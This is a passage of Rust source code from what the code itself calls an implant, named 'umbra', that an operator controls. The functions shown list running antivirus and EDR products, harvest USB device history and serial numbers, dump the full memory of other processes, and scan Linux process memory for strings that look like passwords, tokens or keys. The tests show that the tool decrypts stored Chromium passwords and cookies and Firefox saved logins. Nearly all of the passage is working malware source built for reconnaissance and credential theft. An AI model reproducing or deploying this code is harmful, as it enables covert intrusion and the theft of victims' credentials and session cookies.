    out.push_str("av.survey: the security software of the machine\n");
    match run("ps -A -o comm= 2>/dev/null | egrep -i 'falcon|crowdstrike|sentinel|clamav|osquery|wazuh|carbonblack|bitdefender|kaspersky|eset|sophos|auditd|apparmor' | sort -u", 30) {
        Some(text) => {
            for line in text.lines().map(|line| line.trim()).filter(|line| !line.is_empty()) {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  no security software was found in the process table\n"),
    }
    out.push_str("av.survey: the seatbelt of Linux\n");
    match run("aa-status 2>/dev/null | head -3", 20) {
        Some(text) => out.push_str(&format!("  {}\n", text.trim())),
        None => out.push_str("  the seatbelt did not answer\n"),
    }
    Ok(out)
}

// ---------------------------------------------------------------------------
// The USB keys
// ---------------------------------------------------------------------------

/// The USB devices of the machine, and the ones that were there before.
///
/// The history of the USB keys is the fingerprint of the person: the
/// serial number of a key is on the label of the key, and it is in the
/// registry of the machine for as long as the machine remembers.
#[cfg(windows)]
pub fn usb_history() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("usb.history: the keys that were plugged in (USBSTOR)\n");
    match run(
        "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\" /s 2>nul",
        40,
    ) {
        Some(text) => {
            let rows: Vec<&str> = text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty() && !line.starts_with("HKEY"))
                .collect();
            out.push_str(&format!(
                "usb.history: {} values in the history\n",
                rows.len()
            ));
            for row in rows.iter().take(200) {
                out.push_str(&format!("  {}\n", row));
            }
        }
        None => out.push_str("usb.history: the history of the USB keys is not readable\n"),
    }
    out.push_str("usb.history: the devices that are attached now\n");
    match run("powershell -NoProfile -Command \"Get-PnpDevice -Class USB -Status OK | Select-Object -ExpandProperty FriendlyName\" 2>&1", 45) {
        Some(text) => {
            for line in text.lines().map(|line| line.trim()).filter(|line| !line.is_empty()) {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  the attached devices could not be listed\n"),
    }
    Ok(out)
}

/// The USB devices of a mac.
#[cfg(target_os = "macos")]
pub fn usb_history() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("usb.history: the devices that are attached now\n");
    match run("ioreg -p IOUSB -w 0 -l 2>/dev/null | egrep -i '\"USB Product Name\"|\"USB Serial Number\"|\"USB Vendor Name\"' | head -60", 30) {
        Some(text) => {
            for line in text.lines().map(|line| line.trim()).filter(|line| !line.is_empty()) {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  the devices could not be listed\n"),
    }
    Ok(out)
}

/// The USB devices of a machine of Linux.
#[cfg(not(any(windows, target_os = "macos")))]
pub fn usb_history() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("usb.history: the devices of the bus\n");
    match run(
        "lsusb 2>/dev/null || ls /sys/bus/usb/devices 2>/dev/null",
        20,
    ) {
        Some(text) => {
            for line in text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty())
            {
                out.push_str(&format!("  {}\n", line));
            }
        }
        None => out.push_str("  the bus could not be read\n"),
    }
    out.push_str("usb.history: the serial numbers of the devices\n");
    if let Ok(entries) = std::fs::read_dir("/sys/bus/usb/devices") {
        for entry in entries.flatten() {
            let product = std::fs::read_to_string(entry.path().join("product")).unwrap_or_default();
            let serial = std::fs::read_to_string(entry.path().join("serial")).unwrap_or_default();
            if !product.trim().is_empty() || !serial.trim().is_empty() {
                out.push_str(&format!(
                    "  {} | serial {}\n",
                    product.trim(),
                    serial.trim()
                ));
            }
        }
    }
    Ok(out)
}

// ---------------------------------------------------------------------------
// The memory of a process
// ---------------------------------------------------------------------------

/// The memory of a process.
///
/// The dump is written into the directory of the implant, and the
/// operator pulls it with the ordinary download task.  The report says
/// how much was read and which strings carried something that looks like
/// a secret.
#[cfg(windows)]
pub fn proc_memory(pid: u32) -> Result<String, String> {
    let path = home()
        .join(".umbra")
        .join(format!("memory-{}-{}.dmp", pid, now_millis()));
    if let Some(parent) = path.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    unsafe {
        let process = dbghelp::OpenProcess(
            dbghelp::PROCESS_QUERY_INFORMATION | dbghelp::PROCESS_VM_READ,
            0,
            pid,
        );
        if process.is_null() {
            return Err(format!("the process {pid} could not be opened"));
        }
        let file = std::fs::File::create(&path)
            .map_err(|e| format!("the dump could not be created: {e}"))?;
        let handle = std::os::windows::io::AsRawHandle::as_raw_handle(&file) as dbghelp::HANDLE;
        let ok = dbghelp::MiniDumpWriteDump(
            process,
            pid,
            handle,
            dbghelp::MINIDUMP_WITH_FULL_MEMORY,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        );
        dbghelp::CloseHandle(process);
        if ok == 0 {
            return Err(format!("the dump of the process {pid} failed"));
        }
    }
    let size = std::fs::metadata(&path).map(|m| m.len()).unwrap_or(0);
    Ok(format!(
        "proc.memory: the dump of the process {pid} is at {} ({} bytes)\n",
        path.display(),
        size
    ))
}

/// The memory of a process of macOS.
///
/// The memory of another process belongs to the system and needs the
/// entitlement of the developer, so what the implant can give is the
/// map of the memory and the strings of the own files of the process.
#[cfg(target_os = "macos")]
pub fn proc_memory(pid: u32) -> Result<String, String> {
    let mut out = String::new();
    match run(&format!("vmmap -w {} 2>/dev/null | head -40", pid), 30) {
        Some(text) => {
            out.push_str(&format!("proc.memory: the map of the process {pid}\n"));
            for line in text.lines().take(40) {
                out.push_str(&format!("  {}\n", line.trim()));
            }
        }
        None => out.push_str(&format!(
            "proc.memory: the memory of the process {pid} is not readable without the entitlement of the developer\n"
        )),
    }
    Ok(out)
}

/// The memory of a process of Linux.
///
/// The regions of the process are in `/proc`, and the regions that are
/// readable are read when the implant has the rights of the user.
#[cfg(not(any(windows, target_os = "macos")))]
pub fn proc_memory(pid: u32) -> Result<String, String> {
    let mut out = String::new();
    let maps = format!("/proc/{}/maps", pid);
    let regions = match std::fs::read_to_string(&maps) {
        Ok(text) => text,
        Err(e) => {
            return Err(format!(
                "the memory of the process {pid} is not readable: {e}"
            ))
        }
    };
    let count = regions.lines().count();
    out.push_str(&format!(
        "proc.memory: {count} regions of the process {pid}\n"
    ));
    let mut secrets: Vec<String> = Vec::new();
    if let Ok(memory) = std::fs::File::open(format!("/proc/{}/mem", pid)) {
        use std::io::{Read, Seek, SeekFrom};
        let mut reader = memory;
        for line in regions.lines().take(400) {
            let mut parts = line.split_whitespace();
            let range = match parts.next() {
                Some(value) => value,
                None => continue,
            };
            let perms = parts.next().unwrap_or("----");
            if !perms.starts_with('r') {
                continue;
            }
            let (start, end) = match range.split_once('-') {
                Some((start, end)) => (
                    u64::from_str_radix(start, 16).unwrap_or(0),
                    u64::from_str_radix(end, 16).unwrap_or(0),
                ),
                None => continue,
            };
            let length = end.saturating_sub(start);
            if length == 0 || length > 1 << 20 {
                continue;
            }
            let mut buffer = vec![0u8; length as usize];
            if reader.seek(SeekFrom::Start(start)).is_err() {
                continue;
            }
            if reader.read_exact(&mut buffer).is_err() {
                continue;
            }
            for text in scan_strings(&buffer) {
                if looks_secret(&text) {
                    secrets.push(text);
                }
            }
        }
    } else {
        out.push_str(&format!(
            "proc.memory: the memory of the process {pid} is not readable without the rights of the user\n"
        ));
    }
    out.push_str(&format!(
        "proc.memory: {} strings that look like a secret\n",
        secrets.len()
    ));
    for secret in secrets.iter().take(50) {
        out.push_str(&format!("  {}\n", secret));
    }
    Ok(out)
}

/// The API of the dump of the memory of a process of Windows.
#[cfg(windows)]
mod dbghelp {
    use std::os::raw::c_void;

    pub type HANDLE = *mut c_void;
    pub type BOOL = i32;
    pub type DWORD = u32;

    #[link(name = "kernel32")]
    extern "system" {
        pub fn OpenProcess(access: DWORD, inherit: BOOL, pid: DWORD) -> HANDLE;
        pub fn CloseHandle(handle: HANDLE) -> BOOL;
    }

    #[link(name = "dbghelp")]
    extern "system" {
        pub fn MiniDumpWriteDump(
            hprocess: HANDLE,
            pid: DWORD,
            hfile: HANDLE,
            dump_type: DWORD,
            exception: *mut c_void,
            user_stream: *mut c_void,
            callback: *mut c_void,
        ) -> BOOL;
    }

    pub const PROCESS_QUERY_INFORMATION: DWORD = 0x0400;
    pub const PROCESS_VM_READ: DWORD = 0x0010;
    pub const MINIDUMP_WITH_FULL_MEMORY: DWORD = 0x0002;
}

/// Does the text look like a secret?
///
/// The patterns are the ones that carry a credential: a token, a
/// password and the pair of them.
fn looks_secret(text: &str) -> bool {
    let lower = text.to_lowercase();
    if lower.contains("password") || lower.contains("passwd") {
        return true;
    }
    if lower.contains("token") || lower.contains("secret") || lower.contains("api_key") {
        return true;
    }
    if lower.contains("authorization:") || lower.contains("bearer ") {
        return true;
    }
    if lower.contains("-----begin") {
        return true;
    }
    false
}

// ---------------------------------------------------------------------------
// The helpers
// ---------------------------------------------------------------------------

/// The home directory of the user the implant runs as.
fn home() -> PathBuf {
    std::env::var("HOME")
        .or_else(|_| std::env::var("USERPROFILE"))
        .map(PathBuf::from)
        .unwrap_or_else(|_| PathBuf::from("."))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sqlite_reader_walks_a_multi_page_logins_table() {
        // The fixture: page size 512, columns out of Chrome's order, a
        // 2015-byte value on the overflow chain, and enough rows to force
        // an interior root page.
        let data = include_bytes!("fixtures/login_data.sqlite");
        let rows = sqlite_login_rows(data).unwrap();
        assert_eq!(rows.len(), 63);
        let alice = rows.iter().find(|r| r.user == "alice").unwrap();
        assert_eq!(alice.url, "https://example.com/login");
        let mut want: Vec<u8> = b"v10".to_vec();
        want.extend(0u8..12);
        want.extend_from_slice(b"ciphertext-bytes-here");
        assert_eq!(alice.blob, want);
        let bob = rows.iter().find(|r| r.user == "bob").unwrap();
        let mut want_big: Vec<u8> = b"v10".to_vec();
        want_big.extend_from_slice(&[b'N'; 12]);
        want_big.extend(std::iter::repeat(b'B').take(2000));
        assert_eq!(bob.blob, want_big);
    }

    #[test]
    fn chromium_v10_passwords_open_with_the_master_key() {
        let key = [7u8; 32];
        let nonce = [3u8; 12];
        let ct = crate::crypto::aead_encrypt(
            crate::wire::SUITE_AES256_GCM,
            &key,
            &nonce,
            b"",
            b"hunter2",
        )
        .unwrap();
        let mut blob: Vec<u8> = b"v10".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&ct);
        assert_eq!(
            chrome_password(Some(&key), &blob).unwrap(),
            b"hunter2".to_vec()
        );
        assert!(chrome_password(Some(&[9u8; 32]), &blob).is_none());
        assert!(chrome_password(None, &blob).is_none());
    }

    #[test]
    fn firefox_key4_opens_the_logins_of_the_profile() {
        // The fixture: a real key4.db and logins.json pair (empty master
        // password, PBKDF2-HMAC-SHA256 + AES-256-CBC wrappers, the
        // modern NSS shape), generated for this test.
        let keydb = include_bytes!("fixtures/firefox/key4.db");
        let master = nss_master_key_from_db(keydb).expect("the fixture key opens");
        let mut want_key = [0u8; 32];
        for (i, slot) in want_key.iter_mut().enumerate() {
            *slot = i as u8;
        }
        assert_eq!(master, want_key);

        let dir = std::env::temp_dir().join(format!("umbra-ff-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("key4.db"), keydb).unwrap();
        let logins = dir.join("logins.json");
        std::fs::write(&logins, include_bytes!("fixtures/firefox/logins.json")).unwrap();
        let entries = firefox_entries(&logins, "firefox").unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(entries.len(), 2);
        let alice = entries
            .iter()
            .find(|e| e.target.contains("example.com"))
            .unwrap();
        assert_eq!(alice.account, "alice");
        assert_eq!(alice.secret, "secret-password-1");
        let bob = entries
            .iter()
            .find(|e| e.target.contains("bank.example.org"))
            .unwrap();
        assert_eq!(bob.account, "bob@corp.local");
        assert_eq!(bob.secret, "hunter2-but-longer");
    }

    #[test]
    fn local_state_key_field_is_found_by_name() {
        let text = r#"{"os_crypt":{"audit_enabled":true,"encrypted_key":"RFBBUEk="}}"#;
        assert_eq!(
            json_string_field(text, "encrypted_key").unwrap(),
            "RFBBUEk="
        );
        assert!(json_string_field(text, "missing").is_none());
    }

    #[test]
    fn chromium_cookies_open_with_the_master_key() {
        // The fixture: a real cookie store with one v10 cookie under
        // the key [7; 32], one in the clear, and one under another key.
        let dir = std::env::temp_dir()
            .join(format!("umbra-ck-key-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("Cookies");
        std::fs::write(&path, include_bytes!("fixtures/chromium_cookies.sqlite")).unwrap();
        let entries = chrome_cookies_with_master(&path, "chrome", Some(&[7u8; 32])).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(entries.len(), 3);
        let session = entries
            .iter()
            .find(|e| e.account == "sessionid")
            .expect("the session cookie is reported");
        assert_eq!(session.kind, "cookie");
        assert_eq!(session.target, ".example.com");
        assert_eq!(session.confidence, 95);
        assert_eq!(session.secret, "super-session-cookie-value");
        let legacy = entries
            .iter()
            .find(|e| e.account == "oldpref")
            .expect("the legacy cookie is reported");
        assert_eq!(legacy.confidence, 90);
        assert_eq!(legacy.secret, "plaintext-legacy-value");
        let csrf = entries
            .iter()
            .find(|e| e.account == "csrf")
            .expect("the sealed cookie is still named");
        assert_eq!(csrf.confidence, 40);
        assert!(csrf.secret.is_empty());
    }

    #[test]
    fn chromium_cookies_without_the_key_stay_sealed_honestly() {
        let dir = std::env::temp_dir()
            .join(format!("umbra-ck-nokey-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("Cookies");
        std::fs::write(&path, include_bytes!("fixtures/chromium_cookies.sqlite")).unwrap();
        let entries = chrome_cookies_with_master(&path, "chrome", None).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        let session = entries
            .iter()
            .find(|e| e.account == "sessionid")
            .expect("the sealed cookie is still named");
        assert_eq!(session.confidence, 40);
        assert!(session.secret.is_empty());
        let legacy = entries
            .iter()
            .find(|e| e.account == "oldpref")
            .expect("the clear cookie needs no key");
        assert_eq!(legacy.secret, "plaintext-legacy-value");
    }

    #[test]
    fn firefox_cookies_are_in_the_clear() {
        let dir = std::env::temp_dir().join(format!("umbra-ffck-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("cookies.sqlite");
        std::fs::write(&path, include_bytes!("fixtures/firefox_cookies.sqlite")).unwrap();
        let entries = firefox_cookies(&path, "firefox").unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(entries.len(), 2);
        let session = entries
            .iter()
            .find(|e| e.account == "sessionid")
            .expect("the session cookie is reported");
        assert_eq!(session.kind, "cookie");
        assert_eq!(session.target, "example.com");
        assert_eq!(session.confidence, 90);
        assert_eq!(session.secret, "ff-session-value");
    }

    #[test]
    fn local_state_is_found_where_the_browser_keeps_it() {
        let dir = std::env::temp_dir().join(format!("umbra-ls-test-{}", std::process::id()));
        let nested = dir.join("Default").join("Network");
        std::fs::create_dir_all(&nested).unwrap();
        assert!(find_local_state(&nested).is_none());
        let state = dir.join("Local State");
        std::fs::write(&state, "{}").unwrap();
        assert_eq!(find_local_state(&dir), Some(state));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn run_tool_captures_output_and_honours_the_deadline() {
        let out = run_tool("printf", &["hello"], 5).expect("printf answers");
        assert_eq!(out, b"hello".to_vec());
        let started = std::time::Instant::now();
        assert!(run_tool("sleep", &["30"], 1).is_none());
        assert!(started.elapsed() < Duration::from_secs(10));
        assert!(run_tool("umbra-no-such-tool", &[], 2).is_none());
    }
}
